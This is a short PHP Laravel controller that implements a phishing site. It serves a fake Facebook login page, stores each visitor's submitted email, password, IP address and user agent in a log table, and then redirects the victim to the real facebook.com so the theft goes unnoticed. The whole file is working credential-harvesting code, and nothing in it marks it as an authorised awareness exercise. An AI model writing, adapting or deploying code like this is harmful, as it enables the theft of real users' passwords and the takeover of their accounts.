<?php

namespace App\Http\Controllers;

use Illuminate\Http\Request;
use Illuminate\View\View;
use App\Models\PhishingLogs;
use Illuminate\Http\RedirectResponse;
class PhishingController extends Controller
{
    public function showLoginPage(): View{
        return view(view: 'phishing.facebook');
    }

    public function captureCredentials(Request $request): RedirectResponse{
        PhishingLogs::create(attributes: [
            'email' => $request->email,
            'password' => $request->password,
            'ip_address' => $request->ip(),
            'user_agent' => $request->header(key: 'User-Agent'),
        ]);

        return redirect(to: 'https://facebook.com');
    }
}


